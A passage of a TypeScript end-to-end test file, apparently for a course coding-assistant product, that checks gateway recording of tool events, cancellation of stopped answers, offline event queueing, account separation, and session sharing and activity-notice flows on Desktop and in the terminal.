    )
    return found.length >= expected.length ? found : undefined
  }, "the gateway recording every receipt")
  assert.deepEqual(
    receipts.map((row) => [row.tool_name, row.kind]),
    expected,
  )
  assert(receipts.every((row) => row.step_mode === mode && row.engine >= 12))
  assert.deepEqual(hits, [])
  record(`E05 ${variant} verified the gateway's mode, child receipts, target accesses and student admission`)
}

/**
 * E08 and E09-A: each call the course model makes is stored by the gateway once, as it ran: its tool, kind, MCP server,
 * outcome, step and model, with no path or file content, and a restart sends nothing again. Needs a school that
 * collects activity, a model that answers "READ_FILE <path>" with a Code Mode read and "CALL_TOOL <name>" with that
 * tool, and the gateway's database (JOLLI_E2E_GATEWAY_DB, a Postgres URL, and JOLLI_E2E_GATEWAY_SCHEMA, the org's
 * schema) to read what it stored.
 */
async function toolEvents() {
  const url = process.env.JOLLI_E2E_GATEWAY_DB
  const schema = process.env.JOLLI_E2E_GATEWAY_SCHEMA

  assert(url && schema && /^[a-z0-9_]+$/.test(schema), "JOLLI_E2E_GATEWAY_DB and JOLLI_E2E_GATEWAY_SCHEMA are required")
  await using gateway = new Bun.SQL(url)
  const a = await student("A")
  const target = await groupTask(a, undefined, true)
  const session = await a.startTask(target)
  const prompt = async (text: string) => {
    await a.signed.session.prompt({ sessionID: session, id: `msg_${crypto.randomUUID()}`, text })
    await a.ordinary.experimental.session.wait({ sessionID: session }, { signal: AbortSignal.timeout(60_000) })
  }
  const notice = await a.ordinary.experimental.jolli.toolActivity.notice.get({ courseId: target.task.courseId })

  assert(notice.signIn, "the school does not collect activity, so nothing is reported")
  if (notice.pending)
    assert.deepEqual(
      await a.ordinary.experimental.jolli.toolActivity.notice.acknowledge({
        courseId: target.task.courseId,
        version: notice.version,
        signIn: notice.signIn,
      }),
      { acknowledged: true },
    )

  const stored = async () =>
    (await gateway.unsafe(
      `SELECT e.execution_id, e.request_id, e.tool_index, e.tool_name, e.tool_kind, e.tool_ref, e.mcp_server,
              e.initiator, e.status, e.executed, e.permission, e.guard, e.provider_id, e.model_id, e.surface,
              e.client_version
         FROM ${schema}.agent_tool_events e JOIN ${schema}.agent_sessions s ON s.id = e.session_id
        WHERE s.public_session_id = $1 ORDER BY e.started_at`,
      [session],
    )) as Record<string, unknown>[]
  const before = (await stored()).length
  const notes = path.join(a.root, "e08-notes.txt")
  const inFile = `file-${crypto.randomUUID().slice(0, 8)}`

  await Bun.write(notes, `E08 notes ${inFile}\n`)
  await prompt(`READ_FILE ${notes}`)
  await prompt("CALL_TOOL jolliedu_get_conversation_context")
  // Only the calls the model made are reported, one each; Code Mode's own calls inside a program are not.
  const calls = toolOutputs(a.root, session)
    .map((data) =>
      Schema.decodeUnknownSync(Schema.Struct({ name: Schema.String, state: Schema.Struct({ status: Schema.String }) }))(
        JSON.parse(data),
      ),
    )
    .filter((part) => ["execute", "jolliedu_get_conversation_context"].includes(part.name))
    .slice(-2)

  assert.deepEqual(
    calls.map((call) => call.name),
    ["execute", "jolliedu_get_conversation_context"],
  )
  const rows = (
    await until(async () => {
      const found = await stored()

      return found.length >= before + 2 ? found : undefined
    }, "the gateway storing both calls")
  ).slice(before)

  assert.equal(rows.length, 2, JSON.stringify(rows))
  rows.forEach((row, index) => {
    const call = calls[index]

    assert.equal(row.tool_name, call.name)
    assert.equal(row.status, call.state.status === "completed" ? "completed" : "failed", JSON.stringify(row))
    assert.match(String(row.execution_id), /^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$/)
    assert.match(String(row.request_id), /^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}:\d+$/)
    assert.equal(row.tool_index, 0)
    assert.equal(row.initiator, "agent")
    assert.equal(row.permission, "none")
    assert.equal(row.surface, "cli")
    assert(row.provider_id && row.model_id, JSON.stringify(row))
  })
  assert.deepEqual(
    rows.map((row) => [row.tool_kind, row.tool_ref, row.mcp_server]),
    [
      ["builtin", "execute", null],
      ["mcp", "get_conversation_context", "jolliedu"],
    ],
  )
  const text = JSON.stringify(rows)

  assert(!text.includes(a.root) && !text.includes(inFile), "a stored event carries a path or file content")
  record("E08 each call the course model made is stored once, as it ran, with no path or file content")

  await a.restart()
  await Bun.sleep(15_000)
  assert.equal((await stored()).length, before + 2, "a restart sent the calls again")
  record("E09 a restart sends nothing again")
}

/**
 * E07's real-gateway stop: the student stops an answer the model is still streaming. The step ends interrupted, the
 * gateway is told to cancel that attempt and records it cancelled, the model's late answer does not complete it, and the next
 * message is answered. Needs a model that answers "SLOW_REPLY" with one frame and the rest 25 s later, and the
 * gateway's database (JOLLI_E2E_GATEWAY_DB, JOLLI_E2E_GATEWAY_SCHEMA).
 */
async function stopStep() {
  const started = Date.now()
  const url = process.env.JOLLI_E2E_GATEWAY_DB
  const schema = process.env.JOLLI_E2E_GATEWAY_SCHEMA

  assert(url && schema && /^[a-z0-9_]+$/.test(schema), "JOLLI_E2E_GATEWAY_DB and JOLLI_E2E_GATEWAY_SCHEMA are required")
  await using gateway = new Bun.SQL(url)
  const a = await student("A")
  const target = await groupTask(a, undefined, true)
  const session = await a.startTask(target)
  const attempts = async () =>
    (await gateway.unsafe(
      `SELECT a.client_attempt_id, a.outcome
         FROM ${schema}.agent_turn_attempts a JOIN ${schema}.agent_sessions s ON s.id = a.session_id
        WHERE s.public_session_id = $1 ORDER BY a.started_at`,
      [session],
    )) as { client_attempt_id: string; outcome: string }[]
  const outcome = () => outcomeOf(a.root, session)
  const before = (await attempts()).length

  // The gateway admits an attempt before the model sees it. Wait for an actual
  // fragment so an early cancellation cannot pass the streaming-stop check.
  const stream = a.ordinary.event.subscribe({ signal: AbortSignal.timeout(60_000) })[Symbol.asyncIterator]()
  try {
    assert(!(await stream.next()).done, "the event stream closed before the prompt")
    await a.signed.session.prompt({ sessionID: session, id: `msg_${crypto.randomUUID()}`, text: "SLOW_REPLY please" })
    while (true) {
      const next = await stream.next()
      assert(!next.done, "the event stream closed before the first answer fragment")
      const event = next.value
      if (event.type === "session.text.delta" && event.data.sessionID === session && event.data.delta) break
    }
  } finally {
    await stream.return?.()
  }
  const running = (await attempts()).slice(before).find((attempt) => attempt.outcome === "in_progress")
  assert(running, "the gateway attempt was no longer running after the first answer fragment")
  record("E07 received a streamed answer fragment while the gateway attempt was still running")

  assert.match(running.client_attempt_id, /^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$/)
  await a.ordinary.session.interrupt({ sessionID: session })
  await a.ordinary.experimental.session.wait({ sessionID: session }, { signal: AbortSignal.timeout(30_000) })
  assert.equal(outcome(), "interrupted", "the stop did not end the step")
  await until(
    async () =>
      (await Bun.file(BACKEND_LOG).text())
        .split("\n")
        .some(
          (line) =>
            /POST \/api\/agent\/convos\/\S+\/coding-attempts\/cancel 204/.test(line) &&
            logTime(line) >= started - 1_000,
        ),
    "the gateway accepting the stopped attempt's cancel",
  )
  const ended = async () =>
    (await attempts()).find((attempt) => attempt.client_attempt_id === running.client_attempt_id)?.outcome
  const stopped = await until(async () => {
    const value = await ended()

    return value === "in_progress" ? undefined : value
  }, "the gateway ending the stopped attempt")

  // The cancel names the attempt: a gateway that only saw the connection drop would end it `interrupted`.
  assert.equal(stopped, "cancelled", "the gateway did not cancel the stopped attempt")
  record("E07 a stopped answer ends interrupted, and the gateway cancels that attempt")

  // The model's held frames arrive 25 s after the first; by then the attempt is over and stays so.
  await Bun.sleep(27_000)
  assert.equal(await ended(), stopped, "the model's late answer changed the stopped attempt")
  await a.signed.session.prompt({ sessionID: session, id: `msg_${crypto.randomUUID()}`, text: "And now?" })
  await a.ordinary.experimental.session.wait({ sessionID: session }, { signal: AbortSignal.timeout(60_000) })
  assert.equal(outcome(), "succeeded", "the next message was not answered")
  assert.equal((await attempts()).at(-1)?.outcome, "complete")
  record("E07 the late answer leaves the stopped attempt alone, and the next message is answered")
}

/**
 * E09-A offline: the gateway goes away while a course call runs, so its event cannot be sent. It stays queued through
 * the service's exit, and once the gateway is back the restarted service sends it, stored once. Needs a school that
 * collects activity, a model that answers "FETCH_CLEAN <url>" with a Code Mode fetch,
 * the gateway's database (JOLLI_E2E_GATEWAY_DB, JOLLI_E2E_GATEWAY_SCHEMA) and shell commands that stop and start the
 * backend (JOLLI_E2E_BACKEND_STOP, JOLLI_E2E_BACKEND_START). The backend is started again however the case ends.
 */
async function offlineQueue() {
  const url = process.env.JOLLI_E2E_GATEWAY_DB
  const schema = process.env.JOLLI_E2E_GATEWAY_SCHEMA
  const stop = process.env.JOLLI_E2E_BACKEND_STOP
  const start = process.env.JOLLI_E2E_BACKEND_START

  assert(url && schema && /^[a-z0-9_]+$/.test(schema), "JOLLI_E2E_GATEWAY_DB and JOLLI_E2E_GATEWAY_SCHEMA are required")
  assert(stop && start, "JOLLI_E2E_BACKEND_STOP and JOLLI_E2E_BACKEND_START are required")
  await using gateway = new Bun.SQL(url)
  const shell = async (command: string) => assert.equal(await Bun.spawn(["bash", "-c", command]).exited, 0, command)
  const reachable = async () =>
    // Only whether the backend answers matters here, not the local certificate.
    fetch(new URL("/api/jollicode/tool-events/settings", origin), { tls: { rejectUnauthorized: false } })
      .then((response) => response.status < 500)
      .catch(() => false)
  const release = Promise.withResolvers<void>()
  const reached = Promise.withResolvers<void>()

  using outlet = Bun.serve({
    hostname: "127.0.0.1",
    port: 0,
    idleTimeout: 0,
    async fetch() {
      reached.resolve()
      await release.promise

      return new Response("outlet reached")
    },
  })
  const a = await student("A")
  const target = await groupTask(a, undefined, true)
  const session = await a.startTask(target)
  const notice = await a.ordinary.experimental.jolli.toolActivity.notice.get({ courseId: target.task.courseId })

  assert(notice.signIn, "the school does not collect activity, so nothing is reported")
  if (notice.pending)
    await a.ordinary.experimental.jolli.toolActivity.notice.acknowledge({
      courseId: target.task.courseId,
      version: notice.version,
      signIn: notice.signIn,
    })

  const stored = async () =>
    Number(
      (
        (await gateway.unsafe(
          `SELECT count(*) AS count FROM ${schema}.agent_tool_events e
             JOIN ${schema}.agent_sessions s ON s.id = e.session_id WHERE s.public_session_id = $1`,
          [session],
        )) as { count: string }[]
      )[0]?.count ?? 0,
    )
  const queued = () => {
    using database = new Database(path.join(a.root, "jollicode.db"), { readonly: true })

    return (database.query("SELECT count(*) AS count FROM jolli_tool_activity_event").get() as { count: number }).count
  }
  const before = await stored()
  let down = false

  try {
    await a.signed.session.prompt({
      sessionID: session,
      id: `msg_${crypto.randomUUID()}`,
      text: `FETCH_CLEAN ${new URL("/slow", outlet.url).href}`,
    })
    await reached.promise
    await shell(stop)
    down = true
    await until(async () => !(await reachable()), "the backend going away")
    release.resolve()
    // The call ends while the gateway is away: its event is queued and its upload fails.
    await until(() => queued() > 0, "the call's event queued")
    await a.ordinary.session.interrupt({ sessionID: session })
    await a.ordinary.experimental.session.wait({ sessionID: session }, { signal: AbortSignal.timeout(30_000) })
    await a.stop()
    assert.equal(queued(), 1, "the event did not outlive the service's exit")
    assert.equal(await stored(), before, "the event reached the gateway while it was away")
    record("E09 a call's event the gateway could not take stays queued through the service's exit")

    await shell(start)
    down = false
    await until(reachable, "the backend back")
    await a.start()
    await until(
      async () => ((await stored()) > before ? true : undefined),
      "the queued event sent once the gateway is back",
    )
    await until(() => (queued() === 0 ? true : undefined), "the sent event leaving the queue")
    await Bun.sleep(12_000)
    assert.equal(await stored(), before + 1, "the queued event was stored more than once")
    record("E09 once the gateway is back, the restarted service sends the queued event, stored once")
  } finally {
    release.resolve()
    if (down) await shell(start)
  }
}

/**
 * E01's account boundary on one computer: A answers in a course session, signs out, and B signs in over the same home.
 * Signed out, the course list is empty and the session's next message is refused before any model call; B sees B's own
 * catalog, cannot continue A's session, and cannot start a task with a model the course does not grant. Needs both
 * accounts and the gateway's database (JOLLI_E2E_GATEWAY_DB, JOLLI_E2E_GATEWAY_SCHEMA) to count model attempts.
 */
async function accountSwitch() {
  const url = process.env.JOLLI_E2E_GATEWAY_DB
  const schema = process.env.JOLLI_E2E_GATEWAY_SCHEMA
  const email = process.env.JOLLI_E2E_B_EMAIL
  const password = process.env.JOLLI_E2E_B_PASSWORD

  assert(url && schema && /^[a-z0-9_]+$/.test(schema), "JOLLI_E2E_GATEWAY_DB and JOLLI_E2E_GATEWAY_SCHEMA are required")
  assert(email && password, "JOLLI_E2E_B_EMAIL and JOLLI_E2E_B_PASSWORD are required")
  await using gateway = new Bun.SQL(url)
  const a = await student("A")
  const target = await groupTask(a, undefined, true)
  const session = await a.startTask(target)
  const attempts = async () =>
    Number(
      (
        (await gateway.unsafe(
          `SELECT count(*) AS count FROM ${schema}.agent_turn_attempts a
             JOIN ${schema}.agent_sessions s ON s.id = a.session_id WHERE s.public_session_id = $1`,
          [session],
        )) as { count: string }[]
      )[0]?.count ?? 0,
    )
  // A refused message may be refused as it is sent or end the step it starts; either way it is not answered.
  const send = async (text: string) => {
    const sent = await a.signed.session
      .prompt({ sessionID: session, id: `msg_${crypto.randomUUID()}`, text })
      .then(() => true)
      .catch(() => false)

    // A refusal is final: the step ends at once rather than retrying a request that cannot succeed.
    if (sent)
      await a.ordinary.experimental.session.wait({ sessionID: session }, { signal: AbortSignal.timeout(60_000) })

    return sent ? outcomeOf(a.root, session) : "refused"
  }
  const asA = await a.ordinary.experimental.jolli.course.list()

  assert.equal(await send("Hello from A."), "succeeded")
  const answered = await attempts()

  assert(answered > 0, "the gateway holds no attempt of A's answered message")
  record("E01 A signs in, starts a course task and is answered")

  await a.signed.experimental.credential.logout({ integrationID: "jolli" })
  const signedOut = await a.ordinary.experimental.jolli.course.list()

  assert(signedOut.courses.length === 0 && !signedOut.viewer, JSON.stringify(signedOut).slice(0, 400))
  assert.notEqual(await send("Still there?"), "succeeded", "a signed-out course session was answered")
  assert.equal(await attempts(), answered, "a signed-out message reached the model")
  record(
    "E01 signed out, the course list is empty and the course session's next message is refused before any model call",
  )

  await a.signInAs(email, password)
  const asB = await a.ordinary.experimental.jolli.course.list()

  assert(asB.viewer && asB.viewer.name !== asA.viewer?.name, JSON.stringify(asB.viewer))
  assert.notEqual(asB.account, asA.account)
  const listing = Schema.decodeUnknownSync(TaskList)(
    await a.task("tasks", { courseId: target.task.courseId, assignmentId: target.task.assignmentId }),
  )

  assert(
    ![...listing.tasks, ...(listing.unavailable ?? [])].some(
      (item) => "sessionID" in item && item.sessionID === session,
    ),
    "B's task list offers A's session",
  )
  assert.notEqual(await send("B continuing A's work."), "succeeded", "B continued A's course session")
  assert.equal(await attempts(), answered, "B's message in A's session reached the model")
  record("E01 B, signed in on the same computer, sees B's own catalog and cannot continue A's session")

  const choice = listing.tasks.find((item) => item.partId === target.task.partId)

  assert(choice, `B has no startable row for the task: ${JSON.stringify(listing).slice(0, 400)}`)
  const refused = await a
    .task("start", {
      assignmentId: target.task.assignmentId,
      partId: target.task.partId,
      sessionID: `ses_${crypto.randomUUID().replaceAll("-", "").slice(0, 26)}`,
      courseId: target.task.courseId,
      assistantId: choice.assistantId,
      model: { providerID: choice.model.providerID, id: "not-a-granted-model" },
      groupID: target.groupID,
    })
    .then((output) => JSON.stringify(output))
    .catch((error: unknown) => JSON.stringify({ error: String(error) }))

  // The RPC answers a refused start with its reason, and creates no session.
  assert(
    !refused.includes('"sessionID"') && refused.includes('"error"'),
    `a task started with a model the course does not grant: ${refused}`,
  )
  record("E01 a task cannot be started with a model the course does not grant")
}

/**
 * E11-B1 then E11-B2 from the product UI. A works on Jolli Code Desktop, the only client that shows course sessions and
 * their Share panel: A starts the group task from its assignment dialog, is answered, and shares the session from the
 * Share panel, confirming in its dialog; B reads it through the gateway; A withdraws the card from the task chat, after
 * which B reads nothing and the chat stays. A then shares again and hands the task in, allowing its preview once: the
 * card stands as of the hand-in, the chat offers no withdrawal and the gateway refuses one, and B reads the frozen
 * snapshot. Needs the designated group assignment not yet started by A (it is handed in for good), a model the gateway
 * offers that answers "HAND_IN" with the submit tool, and a desktop that can open windows (WSLg or a display).
 */
async function shareFromDesktop() {
  const b = await student("B")
  const assignment = expected()
  const task = (await groupTask(await student("A"), b, true)).task
  const a = await desktopStudent("A")
  const page = a.page
  const word = `desktop-${crypto.randomUUID().slice(0, 8)}`

  try {
    verifying = true
    await page
      .getByRole("region", { name: "Assignments" })
      .getByRole("button")
      .filter({ has: page.getByText(assignment.title, { exact: true }) })
      .click()
    verifying = false
    const dialog = page.getByRole("dialog").first()

    await dialog.getByRole("button", { name: "Start", exact: true }).click({ timeout: 30_000 })
    await page.getByRole("textbox").last().fill(`Hello from the desktop (${word}).`)
    await page.keyboard.press("Enter")
    await page.getByText("Fixture reply.").first().waitFor({ timeout: 90_000 })
    record("E11 A starts the group task on Desktop and is answered")

    const session = await until(() => a.sessionWith(word), "A's course session in the desktop's database")

    await page.getByRole("button", { name: "Share", exact: true }).first().click()
    const band = page.getByRole("region", { name: "Share with group" })

    await band.getByRole("button", { name: "Share", exact: true }).click({ timeout: 60_000 })
    const confirm = page.getByRole("dialog")

    await confirm.getByText(/^Share this session with .+\?$/).waitFor()
    await confirm.getByRole("button", { name: "Share", exact: true }).click()
    await band.getByText("Shared with your group").waitFor({ timeout: 60_000 })
    record("E11 A shares the course session from the Share panel, confirming in its dialog")

    const opened = await b.ordinary.experimental.jolli.groupChat.openTask(task)

    assert(opened.createdId, JSON.stringify(opened))
    const chatID = opened.createdId
    const read = () =>
      b.ordinary.experimental.jolli.groupChat.sharedSession
        .get({ chatID, sharedSessionID: session })
        .catch(() => undefined)

    await until(async () => ((await read())?.status === "ok" ? true : undefined), "B reading the shared session")
    record("E11 B reads the shared session through the gateway")

    await band.getByRole("button", { name: "Open group chat" }).click()
    const card = page.getByRole("region", { name: "Coding session" }).last()

    await card.getByRole("button", { name: "Withdraw" }).click({ timeout: 60_000 })
    const withdraw = page.getByRole("dialog")

    await withdraw.getByText("Withdraw this shared session?").waitFor()
    await withdraw.getByRole("button", { name: "Withdraw", exact: true }).click()
    await page.getByText("Shared a coding session, then withdrew it").last().waitFor({ timeout: 60_000 })
    await until(async () => ((await read())?.status === "ok" ? undefined : true), "B losing the session")
    assert(
      (await b.ordinary.experimental.jolli.groupChat.get({ chatID })).chat,
      "the task chat went away with the card",
    )
    record("E11 A withdraws the card from the task chat; B reads nothing through it, and the chat stays")

    // E11-B2: shared again, then frozen by the hand-in. Back from the task chat to the session and its Share panel.
    // The desktop routes in place, so the session is opened again from its course's list.
    await page
      .getByRole("button", { name: /· Fixture reply\.$/ })
      .first()
      .click()
    await page.getByRole("button", { name: "Share", exact: true }).first().waitFor({ timeout: 60_000 })
    if (!(await band.isVisible())) await page.getByRole("button", { name: "Share", exact: true }).first().click()
    await band.getByRole("button", { name: /^Share( again)?$/ }).click({ timeout: 60_000 })
    await confirm.getByRole("button", { name: "Share", exact: true }).click()
    await band.getByText("Shared with your group").waitFor({ timeout: 60_000 })
    await until(async () => ((await read())?.status === "ok" ? true : undefined), "B reading the session shared again")
    verifying = true
    assertTarget(path.join(a.root, "data"), session, assignment)
    await page.getByRole("textbox").last().fill("HAND_IN: please submit this course task.")
    await page.keyboard.press("Enter")
    const preview = await until(
      async () => (await a.ordinary.permission.list({ sessionID: session })).find((item) => item.sessionID === session),
      "desktop hand-in preview",
    )
    assert.equal(preview.experimental?.confirmation, "required")
    checkPreview(preview.resources.join("\n"), assignment)
    await page.getByRole("button", { name: "Allow once" }).click({ timeout: 90_000 })
    const frozen = await until(async () => {
      const found = ((await b.ordinary.experimental.jolli.groupChat.get({ chatID })).chat?.messages ?? [])
        .flatMap((message) => {
          const value = cardOf(message.payload)

          return value?.publicSessionId === session ? [{ id: message.id, ...value }] : []
        })
        .at(-1)

      return found?.state === "frozen" ? found : undefined
    }, "the card frozen by the hand-in")

    await confirmSubmitted(b)
    verifying = false
    assert(frozen.frozenAt, "the frozen card says not as of when")
    record("E11 A shares again and hands the task in from Desktop, allowing its preview once; the card is frozen")

    await band.getByRole("button", { name: "Open group chat" }).click()
    const standing = page.getByRole("region", { name: "Coding session" }).last()

    await standing.getByText(/^As of /).waitFor({ timeout: 60_000 })
    assert.equal(await standing.getByRole("button", { name: "Withdraw" }).count(), 0, "a frozen card offers Withdraw")
    const refused = await a.ordinary.experimental.jolli.groupChat.card.withdraw({
      chatID,
      messageId: String(frozen.id),
    })

    assert.equal(refused.code, "card_not_withdrawable", JSON.stringify(refused))
    const snapshot = await read()

    assert(snapshot?.status === "ok" && snapshot.sharedSession?.frozenAt, JSON.stringify(snapshot))
    record("E11 the frozen card offers no withdrawal, the gateway refuses one, and B reads the snapshot")
  } catch (error) {
    await page.screenshot({ path: path.join(a.root, "failure.png") }).catch(() => undefined)
    // What the window offered when the step failed: enough to see a renamed control without the screenshot.
    const names = (role: string) =>
      page
        .getByRole(role)
        .evaluateAll((elements: Element[]) =>
          elements.map((element) => element.getAttribute("aria-label") || element.textContent?.trim().slice(0, 60)),
        )
        .catch(() => [])

    console.error(`Desktop buttons: ${JSON.stringify(await names("button"))}`)
    console.error(`Desktop regions: ${JSON.stringify(await names("region"))}`)
    throw new Error(`${String(error)} (Desktop screenshot in ${a.root} when kept)`, { cause: error })
  }
}

/**
 * E09-B on Desktop: a school that collects activity shows its notice when A opens a course session, as v1's session
 * page did, before anything is captured, and Continue acknowledges it; a course call A's model then makes is reported
 * and stored by the gateway; after a restart, reopening the session shows no notice. Needs activity collection on for
 * the school, the designated group assignment not yet started by A, a model that answers "READ_FILE <path>" with a Code
 * Mode read, and the gateway's database (JOLLI_E2E_GATEWAY_DB, JOLLI_E2E_GATEWAY_SCHEMA).
 */
async function noticeOnDesktop() {
  const url = process.env.JOLLI_E2E_GATEWAY_DB
  const schema = process.env.JOLLI_E2E_GATEWAY_SCHEMA

  assert(url && schema && /^[a-z0-9_]+$/.test(schema), "JOLLI_E2E_GATEWAY_DB and JOLLI_E2E_GATEWAY_SCHEMA are required")
  await using gateway = new Bun.SQL(url)
  // Listing tasks requires the interactive client. The desktop's ordinary API is read-only for this check.
  await groupTask(await student("A"), undefined, true)
  const a = await desktopStudent("A")
  const queued = () => {
    using database = new Database(path.join(a.root, "data", "jollicode.db"), { readonly: true })

    return (database.query("SELECT count(*) AS count FROM jolli_tool_activity_event").get() as { count: number }).count
  }
  const notice = () => a.page.getByRole("dialog").filter({ hasText: "Course activity report" })

  try {
    verifying = true
    await a.page
      .getByRole("region", { name: "Assignments" })
      .getByRole("button")
      .filter({ has: a.page.getByText(expected().title, { exact: true }) })
      .click()
    verifying = false
    await a.page
      .getByRole("dialog")
      .first()
      .getByRole("button", { name: "Start", exact: true })
      .click({ timeout: 30_000 })
    await notice().waitFor({ timeout: 120_000 })
    assert.equal(queued(), 0, "activity was captured before the notice was acknowledged")
    await notice().getByRole("button", { name: "Continue", exact: true }).click()
    await notice().waitFor({ state: "hidden", timeout: 30_000 })
    record(
      "E09 Desktop shows the school's activity notice when the course session opens, before capture; Continue acknowledges it",
    )

    const notes = path.join(a.root, "e09-notes.txt")

    await Bun.write(notes, `E09 notes ${crypto.randomUUID()}\n`)
    await a.page.getByRole("textbox").last().fill(`READ_FILE ${notes}`)
    await a.page.keyboard.press("Enter")
    const session = await until(() => a.sessionWith(notes), "A's course session in the desktop's database")
    const stored = await until(async () => {
      const rows = (await gateway.unsafe(
        `SELECT e.tool_name, e.status, e.surface FROM ${schema}.agent_tool_events e
           JOIN ${schema}.agent_sessions s ON s.id = e.session_id WHERE s.public_session_id = $1`,
        [session],
      )) as { tool_name: string; status: string; surface: string }[]

      return rows.length > 0 ? rows : undefined
    }, "the gateway storing A's course call")

    assert.deepEqual(
      stored.map((row) => [row.tool_name, row.status]),
      [["execute", "completed"]],
      JSON.stringify(stored),
    )
    record(`E09 A's course call on Desktop is reported and stored once (surface ${stored[0]?.surface})`)

    await a.restart()
    // The course session, listed under its course: one separator, where a task chat lists its task and group too.
    await a.page
      .getByRole("region", { name: "Courses" })
      .getByRole("button", { name: /^[^·]+ · [^·]+$/ })
      .first()
      .click()
    await a.page.getByRole("button", { name: "Share", exact: true }).first().waitFor({ timeout: 60_000 })
    await Bun.sleep(15_000)
    assert.equal(await notice().count(), 0, "the acknowledged notice was shown again after a restart")
    record("E09 after a restart, reopening the course session shows no notice: the acknowledgement is kept")
  } catch (error) {
    await a.page.screenshot({ path: path.join(a.root, "failure.png") }).catch(() => undefined)
    throw error
  }
}

/**
 * E09-B in the terminal: with the school collecting activity, the full TUI shows A's pending notice when A's course
 * session opens and only its confirm acknowledges it; mini prints B's pending notice and acknowledges it, as v1's `run`
 * did (`run` itself refuses a course session under D1). Each client runs in a pseudo-terminal (`script`): the TUI against
 * the student's service, mini over the home's own background service, the only one it runs a course session on. Needs both accounts, activity collection on, and a group task startable by both.
 */
async function noticeInTerminal() {
  const a = await student("A")
  const b = await student("B")
  const target = await groupTask(a, b, true)
  const pending = async (current: Student) =>
    (await current.ordinary.experimental.jolli.toolActivity.notice.get({ courseId: target.task.courseId })).pending
  const sessions = { a: await a.startTask(target), b: await b.startTask(await groupTask(b, undefined, true)) }

  assert(await pending(a), "A's notice is not pending, so the school collects no activity or it was acknowledged")
  assert(await pending(b), "B's notice is not pending")
  const tui = terminal(a, ["--session", sessions.a])

  try {
    await until(() => tui.shows("Course activity report"), "the notice in A's TUI", 120_000)
    assert(await pending(a), "the notice was acknowledged before its confirm")
    tui.type("\r")
    await until(async () => !(await pending(a)), "A's notice acknowledged by its confirm")
    record("E09 the TUI shows the notice when the course session opens, and only its confirm acknowledges it")
  } finally {
    await tui.stop()
  }

  // mini runs a course session only over this computer's own service, which vouches for the typing: B's standalone
  // service gives the home over to it, and takes it back to read the acknowledgement.
  await b.stop()
  const mini = terminal(b, ["mini", "--session", sessions.b], false)

  try {
    await until(() => mini.shows("activity report"), "the notice printed by B's mini", 120_000).catch((error) => {
      throw new Error(`${String(error)}; mini drew: ${sanitize(mini.tail())}`, { cause: error })
    })
    // The acknowledgement follows the print; give it a moment before the service stops.
    await Bun.sleep(5_000)
  } finally {
    await mini.stop()
    const stopped = Bun.spawn([binary, "service", "stop"], {
      cwd: b.root,
      env: b.environment,
      stdout: "ignore",
      stderr: "ignore",
    })

    await stopped.exited
  }
  await b.start()
  assert(!(await pending(b)), "B's notice was not acknowledged once mini printed it")
  record(
    "E09 mini, over this computer's own service, prints the notice to the terminal and acknowledges it, as v1's run did",
  )
}

/**
 * A terminal client in a pseudo-terminal of 160 by 48, of the student's service or, without `server`, of the home's own
 * background service: what it has drawn, with escape
 * sequences and spacing dropped so text split by cursor moves still reads whole, and keys to type into it.
 */
function terminal(current: Student, args: readonly string[], server = true) {
  const command = [binary, ...args, ...(server ? ["--server", current.url] : [])]
    .map((arg) => `'${arg.replaceAll("'", "'\\''")}'`)
    .join(" ")
  const child = Bun.spawn(["script", "-qfec", `stty cols 160 rows 48; exec ${command}`, "/dev/null"], {
    cwd: current.root,
    env: { ...current.environment, ...(server ? { JOLLICODE_PASSWORD: current.secret } : {}), TERM: "xterm-256color" },
    stdin: "pipe",
    stdout: "pipe",
    stderr: "pipe",
  })
  const drawn = { text: "" }

  void (async () => {
    for await (const chunk of child.stdout.pipeThrough(new TextDecoderStream()))
      drawn.text += chunk.replace(
        /\x1b\[[0-9;?<>=]*[ -\/]*[@-~]|\x1b\][^\x07\x1b]*(\x07|\x1b\\)|\x1b[()][0-9A-Za-z]|\x1b./g,
        "",
      )
  })()

  return {
    shows: (text: string) => drawn.text.replace(/\s+/g, "").includes(text.replace(/\s+/g, "")),
    /** The end of what it drew, for a failure to say where it stopped. */
    tail: () => drawn.text.replace(/\s+/g, " ").slice(-800),
    type: (keys: string) => {
      child.stdin.write(keys)
      child.stdin.flush()
    },
    stop: async () => {
      child.kill()
      await child.exited
    },
  }
}

/**
 * E12 on Desktop: the dialogs reached from outside the group chat page come up styled, inside the window, wrapping
 * their text and holding focus in a fresh window that has never opened that page, so none of them leans on its styles.
 * From the session's Share panel A shares with the group (an action with a result); the assignment dialog opens from
 * the Assignments list; the sidebar's New group chat opens its form; at a narrow width the assignment dialog still fits,
 * and Escape closes it. Needs the designated group assignment not yet started by A and a model the gateway offers.
 */
async function entriesOnDesktop() {
  // Listing tasks requires the interactive client. The desktop's ordinary API is read-only for this check.
  await groupTask(await student("A"), undefined, true)
  const a = await desktopStudent("A")
  const page = a.page
  /** How a dialog stands: styled (not the browser's default serif), inside the window, not overflowing, focused. */
  const standing = (dialog: { evaluate<T>(fn: (element: HTMLElement) => T): Promise<T> }) =>
    dialog.evaluate((element) => {
      const box = element.getBoundingClientRect()

      return {
        // The browser's own default is a Times serif; the app's stack names its fonts first.
        styled: !/^\s*("?times|serif\s*$)/i.test(getComputedStyle(element).fontFamily),
        inside: box.left >= 0 && box.top >= 0 && box.right <= innerWidth + 1 && box.bottom <= innerHeight + 1,
        wraps: element.scrollWidth <= element.clientWidth + 1,
        focused: element.contains(document.activeElement),
      }
    })
  const expectStanding = async (dialog: Parameters<typeof standing>[0], what: string) =>
    assert.deepEqual(
      await standing(dialog),
      { styled: true, inside: true, wraps: true, focused: true },
      `${what} (font: ${await dialog.evaluate((element) => getComputedStyle(element).fontFamily)})`,
    )

  try {
    const assignments = page.getByRole("region", { name: "Assignments" })
    const listing = page.getByRole("dialog").first()
    const row = assignments.getByRole("button").filter({ has: page.getByText(expected().title, { exact: true }) })
    const openListing = async () => {
      verifying = true
      await row.click()
      verifying = false
      await listing.getByText("Course assignments").first().waitFor({ timeout: 30_000 })
    }

    await openListing()
    await expectStanding(listing, "the assignment dialog")
    await page.keyboard.press("Escape")
    await listing.waitFor({ state: "hidden", timeout: 10_000 })
    record("E12 the assignment dialog opens styled from the Assignments list in a fresh window, and Escape closes it")

